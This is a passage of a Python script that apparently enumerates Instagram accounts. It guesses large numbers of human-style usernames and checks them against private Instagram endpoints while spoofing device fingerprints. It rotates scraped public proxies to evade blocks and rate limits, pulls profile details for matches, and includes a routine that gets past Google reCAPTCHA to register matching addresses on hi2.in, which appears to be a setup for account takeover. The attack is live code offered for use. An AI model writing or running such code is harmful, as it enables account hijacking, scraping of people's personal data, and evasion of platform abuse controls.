    "alexander","benjamin","christopher","dominic","edward","evan","florence","grace","henry","isabella",
    "jasper","katherine","laurence","matthew","nathaniel","ophelia","penelope","quentin","rosalie","samuel",
    "tyler","brandon","austin","hunter","dylan","madison","morgan","paige","brooke",
    "ethan","ryan","cody","trevor","kyle","sean","adam","amber","megan",
    "ashley","brittany","chelsea","courtney","heather","jennifer","kayla","kristen","lindsay","melissa",
    "aiden","bryce","caleb","derek","evan","gavin","hayden","ian","jake","jordan",
    "kendall","logan","mason","owen","peyton","quinn","riley","skylar","tucker",
    # ── Russian/Eastern European ──────────────────────────────────────────────
    "ivan","dmitry","mikhail","alexei","nikolai","sergei","andrei","pavel","roman","artem",
    "anastasia","natasha","olga","tatiana","elena","irina","svetlana","dasha",
    "boris","evgeny","fyodor","georgy","ilya","kirill","leonid","maxim","oleg","ruslan",
    "stanislav","vadim","vasily","viktor","vladislav","vladimir","yuri","andrey","anton","vitaly",
    "alexandra","alina","angelina","darya","dina","ekaterina","galina","inessa","irena",
    "kira","ksenia","larisa","lidia","liliya","lyuba","marina","nadya","nadia","natalia",
    "nataliya","nelli","nelly","oksana","polina","sofya","sonya","tanya","varvara","vera",
    "xenia","yelena","yulia","zhenya","zoya","milena","valeria","vasilisa","veronica","vika",
]

LAST_NAMES = [
    "sharma","verma","gupta","singh","kumar","yadav","patel","joshi","mehta","mishra",
    "pandey","dubey","tiwari","chauhan","rajput","thakur","rao","reddy","nair","menon",
    "iyer","pillai","krishnan","naidu","rajan","chatterjee","banerjee","mukherjee","ghosh","das",
    "bose","roy","sen","dey","chakraborty","ganguly","bhattacharya","dutta","sarkar","biswas",
    "shah","kapoor","malhotra","khanna","chopra","bhatia","anand","saxena","aggarwal","garg",
    "khan","malik","chaudhry","qureshi","sheikh","siddiqui","hussain","mirza","baig","ansari",
    "butt","rana","cheema","bhatti","gondal","lodhi","mughal","warraich","baloch",
    "al","bin","rahman","abdullah","hassan","hussein","ali","omar","mansour","khalil",
    "smith","johnson","williams","jones","brown","davis","miller","wilson","moore","taylor",
    "anderson","thomas","jackson","white","harris","martin","garcia","martinez","robinson","clark",
    "silva","santos","oliveira","souza","lima","pereira","ferreira","alves","costa","carvalho",
    "lee","kim","park","choi","jung","yoon","lim","oh","kwon","jeon",
    "nguyen","tran","le","pham","vo","hoang","dinh","dang","bui","do",
    "subramaniam","venkatesan","krishnamurthy","narayanan","pillai","menon","nair","iyer","rao",
    "ahmed","mohammad","hussain","ali","khan","malik","sheikh","siddiqui","qureshi","ansari",
    "kowalski","wojcik","kowalczyk","kaminski","lewandowski","zielinski","szymanski","wozniak","dąbrowski","kozlowski",
    "müller","schmidt","schneider","fischer","weber","meyer","wagner","becker","schulz","hoffmann",
    "popescu","ionescu","popa","gheorghe","lazar","stan","stoica","dumitru","constantin","munteanu",
    "papadopoulos","nikolaou","georgiou","papadimitriou","alexiou","christodoulou","stavrou","andreou","michaelides",
    "de","van","den","der","ten","berg","boer","smit","bakker","visser",
    "andersen","hansen","jensen","nielsen","petersen","eriksen","larsen","christensen","thomsen","johansson",
]

COMMON_WORDS = [
    "gaming","official","india","love","life","dream","star","king","queen","boss",
    "legend","pro","ninja","dark","shadow","fire","ice","blood","ghost","wolf",
    "lion","tiger","eagle","phoenix","dragon","storm","thunder","lightning","blade","viper",
    "real","true","only","just","pure","best","top","big","mad","wild",
    "desi","hindi","punjabi","bengali","tamil","telugu","marathi","gujarati","rajasthani","bihari",
    "music","photo","art","style","fashion","travel","food","tech","code","hack",
    "cool","dope","swag","vibe","flex","grind","hustle","daily","diary","live",
    "boy","girl","bro","sis","guy","man","lady","babe","baby","cute",
    "pakistan","india","arab","bd","np","lk","sa","ae","ksa","uae",
    "pk","desi","nawab","sultan","amir","prince","princess","queen","royal","elite",
]

NICKNAMES = [
    "sunny","lucky","rinku","sonu","monu","bunty","pintu","pappu","raju","munna",
    "chotu","vicky","rocky","tony","ronny","danny","harry","prince","bablu","guddu",
    "bittu","chintu","gollu","kalu","kaka","dada","baba","babu","raja","chhotu",
    "honey","sweety","pinky","dolly","baby","cutie","shona","janu","sona","rani",
    "golu","tinku","chiku","miku","niku","piku","ruku","suku","tuku","ziku",
]

IG_PREFIXES = [
    "its","the","iam","im","real","only","just","mr","ms","miss","sir",
    "official","xo","xx","hey","hi","yo","aka","dj","mc",
    "bhai","yaar","jaan","dost","bae","love","life",
]

HOT_SUFFIXES = (
    list("123456789") * 30 +
    ["12","21","11","22","99","00","01","10","23","32","45","54"] * 15 +
    ["786","007","123","420","143","69","000","111","222","333","999",
     "100","101","1234","12345","786786","007007"] * 12 +
    [str(n) for n in range(1,100)]  * 5 +
    [str(n) for n in range(100,1000)]
)

SUFFIXES = (
    HOT_SUFFIXES +
    ["","x","xo","xx","vip","pro","yt","ig","tv","pk","in","bd","sa","ae","ksa",
     "_x","_v","_official","_real","_ig","_pk","_in","_bd",
     "official","real","king","queen","boss","star","gaming","bro","sis","xox",
     "bhai","ji","g","yaar","pk","bd","np","lk"]
)

BIRTH_YEARS = [str(y) for y in range(1985, 2008)]
DOB_COMBOS  = (
    [f"{d:02d}{m:02d}" for d in range(1,32) for m in range(1,13)] +
    [f"{m:02d}{d:02d}" for d in range(1,32) for m in range(1,13)] +
    [f"{d:02d}{m:02d}{y%100:02d}" for d in range(1,32) for m in range(1,13) for y in range(95,100)] +
    [str(n) for n in range(1000, 10000)]
)

EXPAND_SUFFIXES = [
    "","1","2","3","12","21","123","786","007",
    "99","100","420","143","11","22","01","0",
]

# ─── MEGA POOL BUILDER (≥95k unique human-style prefixes) ────────────────────
MEGA_POOL  = []
_MEGA_READY = False

def build_mega_pool(target=95000):
    """Combinatorial + random human-style names. Runs once at startup."""
    global MEGA_POOL, _MEGA_READY
    pool = set()
    # 1. base names
    for n in SA_NAMES + GLOBAL_NAMES:
        pool.add(n)
    # 2. first + last (heavy)
    for _ in range(28000):
        f   = random.choice(SA_NAMES + GLOBAL_NAMES)
        l   = random.choice(LAST_NAMES)
        sep = random.choice(['', '_', '.', ''])
        pool.add(f + sep + l)
        if random.random() < 0.35:
            pool.add(f[0] + sep + l)
    # 3. nick + last
    for _ in range(8000):
        n   = random.choice(NICKNAMES)
        l   = random.choice(LAST_NAMES)
        sep = random.choice(['', '_', '.', ''])
        pool.add(n + sep + l)
    # 4. name + word / name + hot
    for _ in range(12000):
        n = random.choice(SA_NAMES + GLOBAL_NAMES)
        pool.add(n + random.choice(COMMON_WORDS))
        pool.add(n + random.choice(HOT_SUFFIXES[:400]))
    # 5. name + year / dob
    for _ in range(8000):
        n = random.choice(SA_NAMES + GLOBAL_NAMES)
        pool.add(n + random.choice(BIRTH_YEARS))
        pool.add(n + random.choice(DOB_COMBOS[:300]))
    # 6. pronounceable random
    vowels = 'aeiou'; cons = 'bcdfghjklmnpqrstvwxyz'
    for _ in range(25000):
        length = random.randint(5, 8); use_v = random.choice([True, False]); s = []
        for _ in range(length):
            s.append(random.choice(vowels if use_v else cons)); use_v = not use_v
        base = ''.join(s); pool.add(base)
        if random.random() < 0.5: pool.add(base + random.choice(HOT_SUFFIXES[:200]))
        if random.random() < 0.3: pool.add(base + random.choice(['x','xx','xo','pro','yt','ig','pk','in']))
    # 7. leet variants
    _lm = {'a':'4','e':'3','i':'1','o':'0','s':'5','t':'7'}
    for _ in range(6000):
        n = random.choice(SA_NAMES + GLOBAL_NAMES)
        lt = ''.join(_lm.get(c, c) for c in n.lower()); pool.add(lt)
        pool.add(lt + random.choice(HOT_SUFFIXES[:150]))
    # 8. digit + letter mixes
    for _ in range(5000):
        letters = ''.join(random.choices(string.ascii_lowercase, k=random.randint(3,6)))
        digits  = ''.join(random.choices(string.digits, k=random.randint(1,4)))
        pool.add(letters + digits if random.random() < 0.5 else digits + letters)
    MEGA_POOL = list(pool); random.shuffle(MEGA_POOL)
    if len(MEGA_POOL) > target: MEGA_POOL = MEGA_POOL[:target]
    _MEGA_READY = True
    return len(MEGA_POOL)

def mega_name():
    if not _MEGA_READY or not MEGA_POOL:
        return random.choice(SA_NAMES + GLOBAL_NAMES)
    return random.choice(MEGA_POOL)

# ─── USER-AGENT ───────────────────────────────────────────────────────────────
IOS_VERSIONS  = ["16_6","17_0","17_1","17_2","17_3","17_4","17_5"]
IOS_DEVICES   = ["iPhone14,2","iPhone14,3","iPhone15,2","iPhone15,3","iPhone16,1","iPhone16,2"]

def ios_ua():
    iv  = random.choice(IOS_VERSIONS)
    dev = random.choice(IOS_DEVICES)
    ver = random.choice([290,300,310,320,330,340])
    return (f"Instagram {ver}.0.0.{random.randint(10,99)} "
            f"({dev}; iOS {iv}; en_US; en-US; "
            f"scale=3.00; 1170x2532; {random.randint(400000000,500000000)})")

def android_ua():
    brand      = random.choice(["samsung","Google","Xiaomi","OnePlus","Nothing","Realme","Redmi"])
    model      = random.choice(["SM-G973F","Pixel 7","M2102J20SG","ONEPLUS A6003","A063"])
    dpi_val    = random.choice(["420","450","440"])
    res_val    = random.choice(["1080x2280","1080x2400","1440x3088"])
    android_ver= random.choice(["11","12","13","14"])
    insta_ver  = random.choice([280,290,300,310,320,330,340])
    return (f"Instagram {insta_ver}.0.0.{random.randint(10,99)} Android "
            f"({android_ver}; {dpi_val}dpi; {res_val}; {brand}; {model}; en_US)")

def random_ua():
    return ios_ua() if random.random() < 0.4 else android_ua()

# ─── PATTERN ENGINE ───────────────────────────────────────────────────────────
VOWELS     = 'aeiou'
CONSONANTS = 'bcdfghjklmnpqrstvwxyz'
LEET_MAP   = {'a':'4','e':'3','i':'1','o':'0','s':'5','t':'7'}

PATTERN_NAMES = [
    "bare_name","name+1digit","name+hotsfx",
    "name+suffix","name+year","first+last","first_last","word+suffix",
    "num+name","leet","pronounceable","short","phone","4digit","dob",
    "ig_prefix","random","expand","+dup","hotseed","mega",
]

def pronounceable(length=6):
    result, use_v = [], random.choice([True, False])
    for _ in range(length):
        result.append(random.choice(VOWELS if use_v else CONSONANTS))
        use_v = not use_v
    return ''.join(result)

def leet(name):
    return ''.join(LEET_MAP.get(c, c) for c in name.lower())

def phone_style():
    s = random.randint(0, 2)
    if s == 0:
        return random.choice(['9','8','7']) + ''.join(random.choices('0123456789', k=9))
    elif s == 1:
        return ''.join(random.choices('0123456789', k=random.randint(6,8)))
    else:
        return '0' + ''.join(random.choices('0123456789', k=9))

# ─── AUTO-TUNE: dynamic pattern weighting ─────────────────────────────────────
# Every AUTO_TUNE_INTERVAL total checks, recalculate hit_rate per pattern
# and rebuild the weighted pool — high-performers get more slots (up to 20x),
# untested patterns get baseline=2 slots until MIN_TUNE_CHECKS data exists.

AUTO_TUNE_INTERVAL = 500       # rebuild pool every N checks
MIN_TUNE_CHECKS    = 40        # min checks per pattern before tuning kicks in
_CYCLE_PATTERNS = [
    "bare_name","name+1digit","name+hotsfx","name+suffix","name+year",
    "first+last","first_last","word+suffix","num+name","leet",
    "phone","4digit","dob","ig_prefix",
]
_weighted_pool      = _CYCLE_PATTERNS[:]      # starts equal
_weighted_pool_lock = Lock()
_last_tune_total    = 0
_tune_count         = 0        # how many rebuilds have happened

def rebuild_weighted_pool():
    """Recalculate slot count per pattern based on hit rate. Called every 500 checks."""
    global _weighted_pool, _tune_count
    new_pool = []
    with lock:
        ph = dict(pattern_hits)
        pc = dict(pattern_checks)
    for pat in _CYCLE_PATTERNS:
        checks = pc.get(pat, 0)
        hits   = ph.get(pat, 0)
        if checks < MIN_TUNE_CHECKS:
            slots = 2  # baseline while gathering data
        else:
            rate  = hits / checks                       # e.g. 0.003 = 0.3% hit rate
            slots = max(1, min(25, int(rate * 4500) + 1))
        new_pool.extend([pat] * slots)
    with _weighted_pool_lock:
        _weighted_pool = new_pool
        _tune_count   += 1

def auto_tune_thread():
    """Background watcher — fires rebuild when enough new checks accumulate."""
    global _last_tune_total
    while True:
        time.sleep(12)
        with lock:
            cur = total
        if cur - _last_tune_total >= AUTO_TUNE_INTERVAL:
            rebuild_weighted_pool()
            rebuild_domain_pool()
            with lock:
                _last_tune_total = total

# ─── PATTERN CYCLE — per-thread deck pulled from weighted pool ────────────────
_tl = _tlocal()

def _next_pat():
    if not getattr(_tl, 'deck', None):
        with _weighted_pool_lock:
            pool = _weighted_pool[:]
        random.shuffle(pool)
        _tl.deck = pool
    return _tl.deck.pop()

def smart_prefix(domain):
    pool = SA_NAMES if domain == '@hi2.in' else GLOBAL_NAMES

    # hot_seeds: 22% chance to use a recent hit prefix → mutation
    with hot_lock:
        use_hot = bool(hot_seeds) and random.random() < 0.22
        seed    = random.choice(list(hot_seeds)) if use_hot else None

    if use_hot and seed:
        if random.random() < 0.55:
            muts = generate_mutations(seed)
            if muts:
                return random.choice(muts), "hotseed"
        return seed, "hotseed"

    pat = _next_pat()

    if pat == "bare_name":
        return random.choice(pool), pat
    elif pat == "name+1digit":
        return random.choice(pool) + random.choice("123456789"), pat
    elif pat == "name+hotsfx":
        return random.choice(pool) + random.choice(HOT_SUFFIXES), pat
    elif pat == "name+year":
        return random.choice(pool) + random.choice(BIRTH_YEARS), pat
    elif pat == "first+last":
        return random.choice(pool) + random.choice(LAST_NAMES), pat
    elif pat == "first_last":
        sep = random.choice(['_','.',''])
        return random.choice(pool) + sep + random.choice(LAST_NAMES), pat
    elif pat == "word+suffix":
        return random.choice(COMMON_WORDS) + random.choice(HOT_SUFFIXES), pat
    elif pat == "num+name":
        num = random.choice(['007','786','123','99','01','000','420'])
        return num + random.choice(pool), pat
    elif pat == "leet":
        return leet(random.choice(pool)) + random.choice(HOT_SUFFIXES[:200]), pat
    elif pat == "pronounceable":
        return pronounceable(random.randint(5,7)), pat
    elif pat == "short":
        chars = 'abcdefghijklmnopqrstuvwxyz'
        return ''.join(random.choices(chars, k=random.randint(2,8))), pat
    elif pat == "phone":
        return phone_style(), pat
    elif pat == "4digit":
        return str(random.randint(1000,9999)), pat
    elif pat == "dob":
        return random.choice(pool) + random.choice(DOB_COMBOS[:500]), pat
    elif pat == "ig_prefix":
        sep = random.choice(['.','_',''])
        return random.choice(IG_PREFIXES) + sep + random.choice(pool), pat
    elif pat == "name+suffix":
        return random.choice(pool) + random.choice(SUFFIXES), pat
    elif pat == "mega":
        return mega_name() + random.choice(["","1","12","x","786","007"]), pat
    else:
        chars = 'abcdefghijklmnopqrstuvwxyz'
        return ''.join(random.choices(chars, k=random.randint(6,8))), pat

# ─── BLOCK SIGNALS ────────────────────────────────────────────────────────────
BLOCK_SIGNALS = [
    "checkpoint_required","challenge_required",
    "rate_limited","too_many_requests","please_wait","consent_required"
]

def is_blocked(text, code):
    if code == 429:
        return True
    tl = text.lower()
    return any(sig in tl for sig in BLOCK_SIGNALS)

# ─── NAME EXTRACTOR ──────────────────────────────────────────────────────────
def extract_name(prefix):
    m = _re.match(r'[^a-zA-Z]*([a-zA-Z]+)', prefix)
    return m.group(1) if m else prefix

# ─── SESSION ──────────────────────────────────────────────────────────────────
def build_session(proxy_str=None):
    s = requests.Session()
    s.mount("https://", requests.adapters.HTTPAdapter(
        pool_connections=1, pool_maxsize=1, max_retries=0
    ))
    if proxy_str:
        s.proxies = {
            'http':  f'http://{proxy_str}',
            'https': f'http://{proxy_str}',
        }
    return s

# ─── PROXY MANAGER ───────────────────────────────────────────────────────────
PROXY_FILE          = 'working_proxies.txt'
PROXY_REFRESH_MIN   = 20          # pool rebuild interval (minutes)
PROXY_CHECK_TIMEOUT = 7           # per-proxy validation timeout (seconds)
PROXY_VALIDATE_THREADS = 100      # concurrent validation workers

PROXY_SOURCES = [
    "https://api.proxyscrape.com/v2/?request=getproxies&protocol=http&timeout=10000&country=all&ssl=all&anonymity=all",
    "https://raw.githubusercontent.com/TheSpeedX/PROXY-List/master/http.txt",
    "https://raw.githubusercontent.com/ShiftyTR/Proxy-List/master/http.txt",
    "https://raw.githubusercontent.com/monosans/proxy-list/main/proxies/http.txt",
]

_proxy_pool      = []
_proxy_index     = 0
_proxy_pool_lock = Lock()
_bad_proxies     = set()
_bad_proxy_lock  = Lock()

def _fetch_raw_proxies():
    """Pull proxy lists from multiple public sources, deduplicate."""
    raw = set()
    for url in PROXY_SOURCES:
        try:
            r = requests.get(url, timeout=15)
            for line in r.text.splitlines():
                line = line.strip()
                if _re.match(r'^\d+\.\d+\.\d+\.\d+:\d+$', line):
                    raw.add(line)
        except Exception:
            pass
    return list(raw)

def _check_one_proxy(proxy_str):
    """Return True only if proxy reaches both Google AND Instagram."""
    px = {'http': f'http://{proxy_str}', 'https': f'http://{proxy_str}'}
    try:
        s = requests.Session()
        r1 = s.get("https://www.google.com", proxies=px, timeout=PROXY_CHECK_TIMEOUT)
        if r1.status_code != 200:
            return False
        r2 = s.get("https://www.instagram.com", proxies=px, timeout=PROXY_CHECK_TIMEOUT)
        return r2.status_code in (200, 301, 302)
    except Exception:
        return False

def _validate_all(raw_list):
    """Validate proxies concurrently, return working list."""
    good        = []
    result_lock = Lock()
    q           = Queue()

    for p in raw_list:
        with _bad_proxy_lock:
            if p not in _bad_proxies:
                q.put(p)

    def _vworker():
        while True:
            try:
                p = q.get_nowait()
            except Exception:
                break
            if _check_one_proxy(p):
                with result_lock:
                    good.append(p)
            q.task_done()

    workers = [Thread(target=_vworker, daemon=True) for _ in range(min(PROXY_VALIDATE_THREADS, q.qsize() or 1))]
    for w in workers:
        w.start()
    q.join()
    return good

def build_proxy_pool(silent=False):
    """Fetch → validate → save → load pool. Called at startup and by refresh thread."""
    global _proxy_pool, _proxy_index
    if not silent:
        print(f"{cyan}[proxy] fetching proxies from {len(PROXY_SOURCES)} sources...{reset}")
    raw = _fetch_raw_proxies()
    if not silent:
        print(f"{cyan}[proxy] {len(raw)} fetched → checking google + instagram...{reset}")
    good = _validate_all(raw)
    with _proxy_pool_lock:
        _proxy_pool  = good
        _proxy_index = 0
    with open(PROXY_FILE, 'w') as f:
        f.write('\n'.join(good))
    if not silent:
        print(f"{green}[proxy] {len(good)} live proxies ready → {PROXY_FILE}{reset}\n")
    return len(good)

def get_next_proxy():
    """Round-robin pick from live pool. Returns None if pool empty."""
    global _proxy_index
    with _proxy_pool_lock:
        if not _proxy_pool:
            return None
        p = _proxy_pool[_proxy_index % len(_proxy_pool)]
        _proxy_index += 1
        return p

def mark_proxy_bad(proxy_str):
    """Remove a proxy from pool permanently after a block."""
    if not proxy_str:
        return
    with _bad_proxy_lock:
        _bad_proxies.add(proxy_str)
    with _proxy_pool_lock:
        try:
            _proxy_pool.remove(proxy_str)
        except ValueError:
            pass

def proxy_refresh_thread():
    """Background: silently rebuild the proxy pool every PROXY_REFRESH_MIN minutes."""
    while True:
        time.sleep(PROXY_REFRESH_MIN * 60)
        build_proxy_pool(silent=True)

# ─── CORE CHECKER — timeout 3s, retries 1 ────────────────────────────────────
def check_instagram_email(session, email, retries=1):
    url    = "https://i.instagram.com/api/v1/bloks/async_action/com.bloks.www.caa.ar.search.async/"
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android= "android-" + secrets.token_hex(8)
    ua     = random_ua()

    payload = {
        'params': json.dumps({
            "client_input_params": {
                "search_query":           email,
                "search_screen_type":     "email_or_username",
                "ig_android_qe_device_id": device,
                "is_whatsapp_installed":  1,
                "accounts_list":          [],
                "fetched_email_list":     [],
            },
            "server_params": {
                "device_id":        android,
                "family_device_id": family,
                "qe_device_id":     device,
                "login_surface":    "login_home",
                "waterfall_id":     str(uuid.uuid4()),
                "is_from_logged_out": 0,
                "login_entry_point":  "logged_out",
                "INTERNAL__latency_qpl_marker_id":   36707139,
                "INTERNAL__latency_qpl_instance_id": random.uniform(6.3e13, 6.5e13),
            }
        }),
        'bk_client_context':  json.dumps({"bloks_version": BLOKS_VERSION, "styles_id": "instagram"}),
        'bloks_versioning_id': BLOKS_VERSION
    }

    headers = {
        'User-Agent':           ua,
        'accept-language':      'en-IN, en-US',
        'x-bloks-version-id':   BLOKS_VERSION,
        'x-ig-android-id':      android,
        'x-ig-app-id':          '567067343352427',
        'x-ig-device-id':       device,
        'x-ig-family-device-id': family,
        'x-mid':                base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime': str(time.time()),
        'x-pigeon-session-id':  f'UFS-{uuid.uuid4()}-0',
        'Content-Type':         'application/x-www-form-urlencoded; charset=UTF-8'
    }

    for attempt in range(retries + 1):
        try:
            r = session.post(url, data=payload, headers=headers, timeout=3)
            if is_blocked(r.text, r.status_code):
                time.sleep(random.uniform(3.0, 7.0))
                return "blocked"
            return email.lower() in r.text.lower()
        except Exception:
            if attempt < retries:
                time.sleep(0.3)
            else:
                return False

# ─── HI2 HELPERS ──────────────────────────────────────────────────────────────

def _random_device_full():
    brand  = random.choice(["samsung","Google","Xiaomi","OnePlus","Nothing","Realme","Redmi"])
    model  = random.choice(["SM-G973F","Pixel 7","M2102J20SG","ONEPLUS A6003","A063"])
    dpi    = random.choice(["420","450","440"])
    res    = random.choice(["1080x2280","1080x2400","1440x3088"])
    av     = random.choice(["11","12","13","14"])
    iv     = random.choice([280,290,300,310,320,330,340])
    device = str(uuid.uuid4())
    family = str(uuid.uuid4())
    android= "android-" + secrets.token_hex(8)
    ua     = (f"Instagram {iv}.0.0.{random.randint(10,99)} "
              f"Android ({av}; {dpi}dpi; {res}; {brand}; {model}; en_US)")
    tz     = str(random.choice([60,330,480,570]))
    return device, family, android, ua, tz

def _check_email_fast(session, email):
    """Fast /check_email/ endpoint — returns True/False/None."""
    device, _, android, ua, _ = _random_device_full()
    try:
        r = session.post(
            "https://i.instagram.com/api/v1/users/check_email/",
            data={"email": email, "device_id": device, "guid": device},
            headers={
                "User-Agent":       ua,
                "Content-Type":     "application/x-www-form-urlencoded; charset=UTF-8",
                "accept-language":  "en-IN, en-US",
                "x-ig-app-id":      "567067343352427",
                "x-ig-device-id":   device,
                "x-ig-android-id":  android,
                "x-ig-app-locale":  "en_IN",
            },
            timeout=6,
        )
        if r.status_code == 200:
            avail = r.json().get("available")
            if avail is True:  return False   # email free → not on IG
            if avail is False: return True    # email taken → on IG
        return None
    except Exception:
        return None

def _bloks_search_full(session, email):
    """Full bloks search with detailed device payload. Returns raw response text."""
    device, family, android, ua, tz = _random_device_full()
    payload = {
        'params': json.dumps({
            "client_input_params": {
                "aac": json.dumps({
                    "aac_init_timestamp": int(time.time()),
                    "aacjid":  str(uuid.uuid4()),
                    "aaccs":   secrets.token_urlsafe(32)
                }),
                "flash_call_permissions_status": {
                    "READ_PHONE_STATE":"PERMANENTLY_DENIED",
                    "READ_CALL_LOG":"DENIED",
                    "ANSWER_PHONE_CALLS":"DENIED"
                },
                "was_headers_prefill_available":0,"network_bssid":None,"sfdid":"",
                "fetched_email_token_list":{},"search_query":email,
                "auth_secure_device_id":"","ig_oauth_token":[],"cloud_trust_token":None,
                "was_headers_prefill_used":0,"sso_accounts_auth_data":[],
                "encrypted_msisdn":"","device_network_info":None,
                "text_input_id":f"akyuf0:{random.randint(50,70)}",
                "zero_balance_state":None,"android_build_type":"release",
                "accounts_list":[],"is_oauth_without_permission":0,
                "ig_android_qe_device_id":device,
                "gms_incoming_call_retriever_eligibility":"client_not_supported",
                "search_screen_type":"email_or_username","is_whatsapp_installed":1,
                "lois_settings":{"lois_token":""},"ig_vetted_device_nonce":None,
                "headers_infra_flow_id":"","fetched_email_list":[]
            },
            "server_params": {
                "event_request_id":str(uuid.uuid4()),"is_from_logged_out":0,
                "layered_homepage_experiment_group":None,"device_id":android,
                "login_surface":"login_home","waterfall_id":str(uuid.uuid4()),
                "INTERNAL__latency_qpl_instance_id":random.uniform(6.3e13,6.5e13),
                "is_platform_login":0,"context_data":"","login_entry_point":"logged_out",
                "INTERNAL__latency_qpl_marker_id":36707139,"family_device_id":family,
                "offline_experiment_group":"caa_iteration_v3_perf_ig_4",
                "access_flow_version":"pre_mt_behavior","is_from_logged_in_switcher":0,
                "qe_device_id":device
            }
        }),
        'bk_client_context': json.dumps({"bloks_version":BLOKS_VERSION,"styles_id":"instagram"}),
        'bloks_versioning_id': BLOKS_VERSION
    }
    headers = {
        'User-Agent':ua,'accept-language':'en-IN, en-US',
        'x-bloks-version-id':BLOKS_VERSION,
        'x-fb-friendly-name':'IgApi: bloks/async_action/com.bloks.www.caa.ar.search.async/',
        'x-ig-android-id':android,'x-ig-app-id':'567067343352427',
        'x-ig-app-locale':'en_IN','x-ig-device-id':device,
        'x-ig-family-device-id':family,'x-ig-timezone-offset':tz,
        'x-mid':base64.urlsafe_b64encode(secrets.token_bytes(18)).decode().rstrip('='),
        'x-pigeon-rawclienttime':str(time.time()),
        'x-pigeon-session-id':f'UFS-{uuid.uuid4()}-0',
        'Content-Type':'application/x-www-form-urlencoded; charset=UTF-8'
    }
    try:
        r = session.post(
            "https://i.instagram.com/api/v1/bloks/async_action/"
            "com.bloks.www.caa.ar.search.async/",
            data=payload, headers=headers, timeout=10
        )
        return r.text
    except Exception:
        return None

def check_ig_email_hi2(session, email):
    """2-step IG check: fast endpoint first, bloks fallback. Returns (bool, raw_text)."""
    fast = _check_email_fast(session, email)
    if fast is False: return (False, None)
    if fast is True:
        text = _bloks_search_full(session, email)
        return (True, text)
    text = _bloks_search_full(session, email)
    if text and email.lower() in text.lower():
        return (True, text)
    return (False, None)

def extract_from_bloks_hi2(text):
    if not text: return None, None
    username = user_id = None
    m = _re.search(r'"username"\s*:\s*"([^"]{1,40})"', text)
    if m: username = m.group(1)
    m = _re.search(r'"pk"\s*:\s*"?(\d{5,20})"?', text)
    if m: user_id = m.group(1)
    return username, user_id

def fetch_profile_hi2(session, username, user_id=None):
    _, _, android, ua, _ = _random_device_full()
    ig_headers_mobile = {
        'User-Agent':      ua,
        'x-ig-app-id':     '567067343352427',
        'x-ig-android-id': android,
        'accept-language': 'en-IN, en-US',
    }
    def _parse(u):
        return {
            'username' : u.get('username', username or 'N/A'),
            'full_name': u.get('full_name', 'N/A'),
            'bio'      : u.get('biography', 'N/A'),
            'followers': u.get('follower_count', 'N/A'),
            'following': u.get('following_count', 'N/A'),
            'private'  : u.get('is_private', False),
            'verified' : u.get('is_verified', False),
        }
    if user_id:
        try:
            r = session.get(f"https://i.instagram.com/api/v1/users/{user_id}/info/",
                            headers=ig_headers_mobile, timeout=8)
            u = r.json().get('user', {})
            if u: return _parse(u)
        except Exception: pass
        try:
            r = session.get(
                f"https://www.instagram.com/api/v1/users/{user_id}/info/",
                headers={'User-Agent':_WEB_UA,'x-ig-app-id':'936619743392459','Accept':'application/json'},
                timeout=8)
            u = r.json().get('user', {})
            if u: return _parse(u)
        except Exception: pass
    if username:
        try:
            r = session.get(
                f"https://www.instagram.com/api/v1/users/web_profile_info/?username={username}",
                headers={'User-Agent':_WEB_UA,'x-ig-app-id':'936619743392459','Accept':'application/json'},
                timeout=8)
            u = r.json().get('data',{}).get('user',{})
            if u:
                return {
                    'username' : u.get('username', username),
                    'full_name': u.get('full_name','N/A'),
                    'bio'      : u.get('biography','N/A'),
                    'followers': u.get('edge_followed_by',{}).get('count','N/A'),
                    'following': u.get('edge_follow',{}).get('count','N/A'),
                    'private'  : u.get('is_private',False),
                    'verified' : u.get('is_verified',False),
                }
        except Exception: pass
    return None

# ─── RECAPTCHA SOLVER ─────────────────────────────────────────────────────────
_ver_lock  = Lock()
_ver_cache = {"version": None, "ts": 0.0}

def _get_version(sess):
    with _ver_lock:
        if _ver_cache["version"] and time.time() - _ver_cache["ts"] < 3600:
            return _ver_cache["version"]
    try:
        r = sess.get("https://www.google.com/recaptcha/api.js",
                     headers={"User-Agent": _WEB_UA}, timeout=8)
        m = _re.search(r"/releases/([\w-]+)/", r.text)
        if m:
            with _ver_lock:
                _ver_cache["version"] = m.group(1)
                _ver_cache["ts"]      = time.time()
            return m.group(1)
    except Exception:
        pass
    return "rAqPVhe2JMK6mSJKi8r_vw"

def _get_token_with_session(sess):
    version = _get_version(sess)
    cb      = "".join(random.choices(string.ascii_lowercase + string.digits, k=10))
    sess.headers.update({"User-Agent": _WEB_UA, "Accept-Language": "en-US,en;q=0.9"})
    anchor_url = (
        f"https://www.google.com/recaptcha/api2/anchor"
        f"?ar=1&k={_SITEKEY}&co={_CO}&hl=en&v={version}&size=invisible&cb={cb}"
    )
    try:
        r1 = sess.get(anchor_url, timeout=8)
    except Exception:
        return None
    challenge = None
    for pat in (r'"rresp","([^"]+)"', r'id="recaptcha-token" value="([^"]+)"'):
        m = _re.search(pat, r1.text)
        if m:
            challenge = m.group(1)
            break
    if not challenge:
        return None
    payload = (
        f"v={version}&reason=q&c={urllib.parse.quote(challenge)}"
        f"&k={_SITEKEY}&co={_CO}&hl=en&size=invisible"
        f"&chr=%5B89%2C64%2C27%5D&vh=13599012192&bg=!GgA4oQEAABkEBQAAAA"
    )
    try:
        r2 = sess.post(
            f"https://www.google.com/recaptcha/api2/reload?k={_SITEKEY}",
            data=payload,
            headers={"Content-Type": "application/x-www-form-urlencoded", "Referer": anchor_url},
            timeout=8,
        )
    except Exception:
        return None
    for pat in (r'"rresp","([^"]+)"', r'\["rresp","([^"]+)"'):
        m = _re.search(pat, r2.text)
        if m:
            return m.group(1)
    return None

# ─── HI2 CHECKER ─────────────────────────────────────────────────────────────
def hi2_check(username, domain, proxy=None):
    """Solve reCAPTCHA in-session → POST hi2.in/api/custom. Returns available/taken/error/rate_limited."""
    sess     = build_session(proxy)
    token_rc = _get_token_with_session(sess)
    if not token_rc:
        return "error"
    try:
        r = sess.post(
            "https://hi2.in/api/custom",
            data={"domain": domain, "prefix": username, "recaptcha": token_rc},
            headers={
                "Content-Type": "application/x-www-form-urlencoded",
                "Origin":       "https://hi2.in",
                "Referer":      "https://hi2.in/",
                "User-Agent":   _WEB_UA,
            },
            timeout=10,
        )
        if r.status_code == 429:
            return "rate_limited"
        if r.status_code == 200:
